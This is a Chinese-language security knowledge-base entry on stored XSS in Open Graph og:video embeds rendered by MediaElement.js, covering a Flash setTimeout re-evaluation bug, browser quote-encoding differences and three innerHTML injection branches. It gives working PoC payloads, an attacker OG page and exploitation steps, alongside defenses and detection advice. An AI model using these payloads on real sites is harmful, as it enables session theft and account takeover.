---
id: web-generic-xss-opengraph-og-video-mediaelement-ogvideourl-stored
title: Open Graph og:video 视频嵌入存储型 XSS：og:video:secure_url 进 MediaElement 播放器，FlashMediaElement.swf 以 setTimeout 二次求值 log("[VIDEO_URL]") 且浏览器对 URL 双引号编码不同（Chrome≤64、IE/Edge、Safari 的 fragment 不编码）→ 注入；无 Flash 时 ogVideoUrl 直接拼 innerHTML（iframe src 属性逃逸、错误提示 a href、Silverlight initParams 逗号注入 id）
type: scenario
domain: web
path: web/generic/xss
technique: opengraph-og-video-ogvideourl-mediaelement-stored-xss
tags:
- xss
- stored-xss
- opengraph
- og-video
- mediaelement
- flash
- settimeout
- dom-xss
- attribute-injection
- silverlight
- url-encoding
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1469
  verified_at: '2026-12-21T10:27:51+08:00'
  notes: 已对照原文核对；OG 元数据抓取流程、Flash setTimeout 二次求值与浏览器 URL 引号编码差异、无 Flash 的 innerHTML 拼接变体均与原文一致；原文未给受影响版本，留空；未做环境复现
url: /docs/web/generic/xss/web-generic-xss-opengraph-og-video-mediaelement-ogvideourl-stored/
draft: false
kb_aliases:
- Open Graph og:video XSS
- og:video:secure_url 注入
- og:video:type 注入
- ogVideoUrl 存储型 XSS
- MediaElement 播放器存储型 XSS
- FlashMediaElement.swf XSS
- Flash-to-JS setTimeout 二次求值
- 浏览器 URL 双引号编码差异
- iframe src 属性逃逸 onload
- Silverlight initParams 逗号注入 id
---

## 一句话结论

社交平台帖子贴入 URL 时按 Open Graph 协议抓取 `og:video:type`/`og:video:secure_url`；受害者点播放按钮后，站点把攻击者可控的 `ogVideoUrl` 交给 MediaElement 播放器渲染：走 Flash 时 `FlashMediaElement.swf` 用 `setTimeout('log("[VIDEO_URL]")', 0)` 把含视频 URL 的字符串交给 JS 二次求值，只要 URL 里有一个未被百分号编码的 `"` 就能跳出 `log()` 字符串执行任意 JS；而浏览器对 URL 中 `"` 的编码各不相同（Firefox 全编码；Chrome≤64、Safari 不编码 fragment 内的 `"`；IE/Edge 的 query 与 fragment 都不编码），在 Chrome≤64 等浏览器上 `http://attacker.example/video.flv#"+alert(document.domain+" XSSed!")+"` 即在站内域名上下文中触发存储型 XSS。无 Flash 分支把 `ogVideoUrl` 直接拼进 innerHTML（iframe src 属性逃逸、错误提示 `a href`、Silverlight `initParams` 逗号注入 `id`），同样是存储型 XSS；这批代码来自开源库 MediaElement.js，WordPress 默认短代码也用该库，同类问题同样影响 WordPress。

## 原理

- **Open Graph 视频嵌入流程**（原文）：
  1. 攻击者在帖子中发布一个 URL；
  2. 平台服务器读取该 URL（服务端抓取）并解析 Open Graph 元标签，提取标题、封面图、`og:video:type`（原文称 ogVideoType）、`og:video:secure_url`（原文称 ogVideoUrl）、`og:video:width/height` 等；
  3. 受害者通过封面图和播放按钮看到这个帖子；
  4. 点击播放按钮时，页面用元标签里的视频信息加载播放器——注入的代码在这一步执行。
  - 原文顺带指出：第 2 步服务端抓取用户 URL 通常易有 SSRF；若站点在关键页面用 `X-Frame-Options: SAMEORIGIN` 又允许攻击者在同一子域注入任意 iframe，还可能 Clickjacking——原文声明该平台这类问题均未发现。
  - 点击播放后，页面先发 XHR 向站点服务器取 `ogVideoType` 与 `ogVideoUrl`；`ogVideoUrl` 虽然「经过了正确编码」，但仍可包含任意特殊字符（如 `https://attacker.example?"'<\`）。
  - 若 ogVideoType 为 `iframe` 或 `swf player`，站点加载外部 iframe、不在自己的上下文里播放；否则用 MediaElement.js 直接在站内域名下处理视频加载。
- **Flash 路线（ogVideoType = `video/flv`）**：站点在站内上下文用 `<embed>` 加载 `FlashMediaElement.swf`（FlashME.swf），把 ogVideoUrl 传给它播放；FlashME.swf 通过 Flash-to-javascript 向 JS 发「视频播放/结束」日志，代码为 `setTimeout('log("[VIDEO_URL]")', 0)`。`setTimeout` 传字符串时与 eval 类似（把字符串当指令执行），是危险函数。VIDEO_URL 在 Flash 一侧做了外层字符串转义（`"` → `\"`），但 setTimeout 二次求值后引号恢复原样：`setTimeout("log(\"http://attacker.example/video.flv?\"payload\")", 0);` 实际执行的是 `log("http://attacker.example/video.flv?"[payload]")`，可注入 XSS。
- **进 Flash 之前的转换**：
  ```js
  function absolutizeUrl(ogVideoUrl) {
    var tempDiv = document.createElement('div');
    tempDiv.innerHTML = '<a href="' + ogVideoUrl.toString().split('"').join('&quot;') + '">x</a>';
    return tempDiv.firstChild.href;
  }
  flashDiv.innerHTML = '<embed src="FlashME.swf?videoFile=' + encodeURI(absolutizeUrl(ogVideoUrl)) + '" type="application/x-shockwave-flash">';
  ```
  `absolutizeUrl` 用当前协议和 JS 上下文的域把相对 URL 转成绝对（URL 解析交给浏览器）；它先把 `"` 换成 `&quot;` 再 innerHTML，但浏览器解析后经 `a.href` 属性重新序列化 URL 时，是否把 `"` 百分号编码取决于浏览器。`encodeURI` 之后 Flash 接收时会自动 URL 解码，所以可忽略 encodeURI——Flash 最终看到的是浏览器序列化后的结果。
- **浏览器 URL 引号编码差异**（原文实测）：
  - Firefox：URL 中所有 `"` 都编码 → `absolutizeUrl('http://attacker.example/video.flv#"payload')` 返回 `http://attacker.example/video.flv#%22payload`，Flash 发出 `setTimeout("log(\"http://attacker.example/video.flv?%22payload\")", 0);` → 生成 `log("http://attacker.example/video.flv?%22[payload]")`，不是 XSS；
  - Chrome（≤64）：哈希（fragment）以外的 `"` 才编码（原文注：Chrome 65 起行为已改为与 Firefox 相同，所有 `"` 都编码）→ 返回 `http://attacker.example/video.flv#"payload` → 注入成功；
  - IE 和 Edge：哈希部分（fragment）与搜索部分（query）里的 `"` 都不编码；
  - Safari：哈希部分里的 `"` 不编码。
  - 原文结论：不要让浏览器替你解析 JavaScript 代码里的 URL——各浏览器编码方式不同且随时会变（Chrome 64 → 65），应当用白名单正则。
  - 最终 payload：ogVideoUrl = `http://attacker.example/video.flv#"+alert(document.domain+" XSSed!")+"` → 页面执行 `log("http://attacker.example/video.flv?"+alert(document.domain+" XSSed!")+"")` → 弹出 document.domain。
  - 修复：Flash 不再用 setTimeout，改为 `log("http://attacker.example/video.flv?\"payload")`（`"` 已被正确转义为 `\"`）。
- **无 Flash 分支（站内 DOM 拼接）**：
  - ogVideoType 为视频平台类型（原文取值 `video/` + 某视频平台名）时：
    ```js
    ogVideoUrl = absolutizeUrl(ogVideoUrl);
    ogVideoUrl = ogVideoUrl.substr(ogVideoUrl.lastIndexOf('/') + 1);
    playerDiv.innerHTML = '<iframe src="https://player.<视频平台>/video/' + ogVideoUrl + '?api=1"></iframe>';
    ```
    `absolutizeUrl` 的结果未经编码就拼进 innerHTML：ogVideoUrl = `http://attacker.example/#" onload="alert(document.domain)"` → `<iframe src="https://player.<视频平台>/video/#" onload="alert(document.domain)" ?api=1"></iframe>`（属性逃逸）。修复：加 `ogVideoUrl.split('"').join('&quot;')`。
  - ogVideoType 为未知类型（如 `video/nothing`）时，站点显示含 ogVideoUrl 链接的错误信息：`errorDiv.innerHTML = '<a href="' + absolutizeUrl(ogVideoUrl) + '">'`；payload `https://attacker.example/#"><img/src="xxx"onerror="alert(document.domain)` → `<a href="https://attacker.example/#"><img src="xxx" onerror="alert(document.domain)">`。
  - ogVideoType = `silverlight`：加载 `silverlightmediaelement.xap`，`params = ["file=" + ogVideoUrl, "id=playerID"];`，`silverlightDiv.innerHTML = '<object data="data:application/x-silverlight-2," type="application/x-silverlight-2"><param name="initParams" value="' + params.join(',').split('"').join('&quot;') + '" /></object>';`。Silverlight 的参数不用 URL 的 `&` 分隔而用 `,` 分隔——ogVideoUrl 里逗号之后的内容会被当成另一个参数。payload `https://attacker.example/#,id=alert(document.domain)&` → initParams 值 `file=https://attacker.example/#,id=alert(document.domain)&,id=playerID`；Silverlight 只认第一次出现的 `id`，值为 `alert(document.domain)&`；Silverlight 随后调用 JS 函数 `[id]_init()` → 执行 `alert(document.domain)&_init()` → XSS。
- **MediaElement.js / WordPress 共性**：这些含漏洞的代码并非该平台自研，而是嵌入视频用的开源库 MediaElement.js；WordPress 处理短代码时默认使用它，所以 WordPress 评论或作者撰写的文章里也能植入同样的存储型 XSS（原文注：WordPress 中作者角色不允许执行 JavaScript）。向 WordPress 反馈后，2018 年 2 月发布了 MediaElement.js 相关 XSS 的修复；该平台随后也删除了所有 MediaElement 组件、改用新的外部视频处理方式。

## 触发条件

- 站点具备「帖子贴 URL → 服务端抓取 Open Graph 元数据 → 视频嵌入」流程，且嵌入播放器在站内上下文用 MediaElement.js 渲染（由 `og:video:type` 决定走 Flash 还是 DOM 分支）。
- 普通用户可发布内容（帖子/评论等能被存储并被他人浏览），攻击者能托管含任意 OG 标签的页面与视频 URL。
- Flash 路线：浏览器仍加载 FlashMediaElement.swf，且浏览器不编码 payload 所在位置的 `"`（Chrome≤64、IE、Edge、Safari 的 fragment；Firefox 全编码，不成立）。
- DOM 路线：对应分支（视频平台 iframe、未知类型错误提示、silverlight）直接 innerHTML 拼接且未转义 `"`，取决于 ogVideoType 取值。
- 存储型：嵌入内容随帖子保存，任何点开帖子的用户都会触发，无需交互式输入。

## 利用步骤

1. 在可控站点放一个页面，在 `<head>` 写 Open Graph 元标签：`og:video:type`（选分支）、`og:video:secure_url`（payload URL）、可选 `og:video:width/height`、`og:image`：
   - Flash 分支：`og:video:type=video/flv`，`og:video:secure_url=http://attacker.example/video.flv#"+alert(document.domain+" XSSed!")+"`（需 Chrome≤64 / IE / Edge / Safari）；
   - 视频平台 iframe 分支：`og:video:type=video/<平台>`，`og:video:secure_url=http://attacker.example/#" onload="alert(document.domain)"`；
   - 未知类型分支：`og:video:type=video/nothing`，`og:video:secure_url=https://attacker.example/#"><img/src="xxx"onerror="alert(document.domain)`；
   - Silverlight 分支：`og:video:type=silverlight`，`og:video:secure_url=https://attacker.example/#,id=alert(document.domain)&`。
2. 在目标站点发帖，正文放该页面 URL；等平台服务端抓取 OG 元数据（帖子渲染出封面图 + 播放按钮）。
3. 受害者（或自己）点击播放按钮：页面 XHR 取 ogVideoType/ogVideoUrl → 按类型走 Flash / innerHTML 分支 → 注入 JS 在站点域上下文执行。
4. 帖子持久化，其他用户点开即触发（存储型）；实际利用时把 alert 换成窃取 cookie/会话、以受害者身份发请求等载荷。

## PoC

攻击者页面（OG 元标签）：

```html
<!DOCTYPE html>
<html>
<head>
<meta property="og:video:type" content="video/flv">
<meta property="og:video:secure_url" content='http://attacker.example/video.flv#"+alert(document.domain+" XSSed!")+"'>
<meta property="og:video:width" content="718">
<meta property="og:video:height" content="404">
<meta property="og:image" content="https://attacker.example/cover.jpg">
</head>
<body></body>
</html>
```

站点把 ogVideoUrl 送进 Flash 前的转换（原文）：

```js
function absolutizeUrl(ogVideoUrl) {
  var tempDiv = document.createElement('div');
  tempDiv.innerHTML = '<a href="' + ogVideoUrl.toString().split('"').join('&quot;') + '">x</a>';
  return tempDiv.firstChild.href;
}
flashDiv.innerHTML = '<embed src="FlashME.swf?videoFile=' + encodeURI(absolutizeUrl(ogVideoUrl)) + '" type="application/x-shockwave-flash">';
```

Flash → Flash-to-JS 的 setTimeout 二次求值：

```js
// FlashME.swf 发出的日志指令
setTimeout('log("[VIDEO_URL]")', 0)
// 注入 payload 后 Flash 发出
setTimeout("log(\"http://attacker.example/video.flv?\"+alert(document.domain+\" XSSed!\")+\"\")", 0);
// setTimeout 求值后站点实际执行
log("http://attacker.example/video.flv?"+alert(document.domain+" XSSed!")+"")
```

无 Flash 分支 1：视频平台 iframe src 属性逃逸：

```js
ogVideoUrl = absolutizeUrl(ogVideoUrl);
ogVideoUrl = ogVideoUrl.substr(ogVideoUrl.lastIndexOf('/') + 1);
playerDiv.innerHTML = '<iframe src="https://player.<视频平台>/video/' + ogVideoUrl + '?api=1"></iframe>';
// ogVideoUrl = http://attacker.example/#" onload="alert(document.domain)"
// → <iframe src="https://player.<视频平台>/video/#" onload="alert(document.domain)" ?api=1"></iframe>
```

无 Flash 分支 2：未知类型错误提示链接：

```js
errorDiv.innerHTML = '<a href="' + absolutizeUrl(ogVideoUrl) + '">'
// ogVideoUrl = https://attacker.example/#"><img/src="xxx"onerror="alert(document.domain)
// → <a href="https://attacker.example/#"><img src="xxx" onerror="alert(document.domain)">
```

无 Flash 分支 3：Silverlight initParams 逗号注入 id：

```js
params = ["file=" + ogVideoUrl, "id=playerID"];
silverlightDiv.innerHTML = '<object data="data:application/x-silverlight-2," type="application/x-silverlight-2"><param name="initParams" value="' + params.join(',').split('"').join('&quot;') + '" /></object>';
// ogVideoUrl = https://attacker.example/#,id=alert(document.domain)&
// initParams = file=https://attacker.example/#,id=alert(document.domain)&,id=playerID
// Silverlight 取第一个 id（alert(document.domain)&）→ 调用 alert(document.domain)&_init()
```

## 变体与关联

- 相邻场景（sink 不同）：[[web-generic-xss-opengraph-og-video-embed-trust-stored-iframe-phishing]]（把 og:video 直接当 iframe src 的跨源 iframe 钓鱼）、[[web-generic-xss-oembed-provider-proxy-rewrite-stored-iframe-phishing]]（oEmbed provider 未验证嵌入）。
- Flash 参数/ExternalInterface 类：[[web-generic-xss-flash-swf-parameter-injection]]、[[web-generic-xss-flash-as2-as3-geturl-externalinterface-asfunction-payloads]]。
- innerHTML 字符串拼接属性逃逸同类：[[web-generic-xss-jquery-iframe-html-string-attr-breakout-dom-xss]]。
- 浏览器对 URL 特殊字符处理差异致 XSS 的另一例：[[web-generic-xss-javascript-uri-percent-decode-quote-firefox-nav-halt]]。
- 同一库影响 WordPress：WordPress 默认短代码使用 MediaElement.js，原文称同类存储型 XSS 在评论/作者文章中成立（作者角色不允许执行 JavaScript）。
- 保护边界：`og:video:type` 为 `iframe`/`swf player` 时站点走外部 iframe，不在站内上下文，不构成本卡的注入；ogVideoUrl 在进入 XHR 结果前会被平台「正确编码」，但引号等特殊字符仍可保留。

## 检测与防御

- 防御：不要把 Open Graph 元数据里的 URL 直接拼进同源 innerHTML——对 `"`/`<`/`>`/`&` 做实体编码（如 `.split('"').join('&quot;')`）或改用 DOM API 赋属性（`iframe.src = ...`、`a.href = ...`），不要字符串拼 innerHTML。
- 防御：不要用 `setTimeout`/`setInterval` 的字符串形式做 Flash→JS 通信（会二次求值）；用数据通道（如正确的 `\"` 转义 + `log("...")` 直接调用，或 JSON 序列化），Flash 端/宿主侧都不要把字符串当代码求值。
- 防御：不要依赖浏览器对 URL 中特殊字符的自动编码/规范化来「转义」——Firefox、Chrome、IE、Edge、Safari 行为不一致且会变（Chrome 64→65），应使用白名单正则校验 URL 的 scheme/字符集。
- 防御：`og:video:type` 只允许受控枚举值；未知类型不要渲染含 URL 的富 HTML 错误提示；Silverlight/Flash 等插件的逗号分隔 initParams 需按分隔符转义，更好的做法是弃用插件；第三方播放器库（MediaElement.js 等）及时跟进安全更新（WordPress 2018-02 修复）。
- 检测：页面中来自 OG 标签的 URL 含 `"`、`<`、`>`、`,` 等特殊字符；`og:video:type` 异常值；拼接出的 iframe 出现 `onload`/`onerror` 事件属性；播放按钮交互后 DOM 出现带事件属性的新节点（CSP 报告/前端监控）；贴文外链 OG 元数据与常规视频平台不符。
- 原文建议：Open Graph（及 json-ld 等替代品）展示外部富内容时要小心 SSRF、XSS、Clickjacking；基于 XHR + DOM Mutation + 外部内容的动态 XSS 自动工具检测不到，需要深入代码审查与调试。
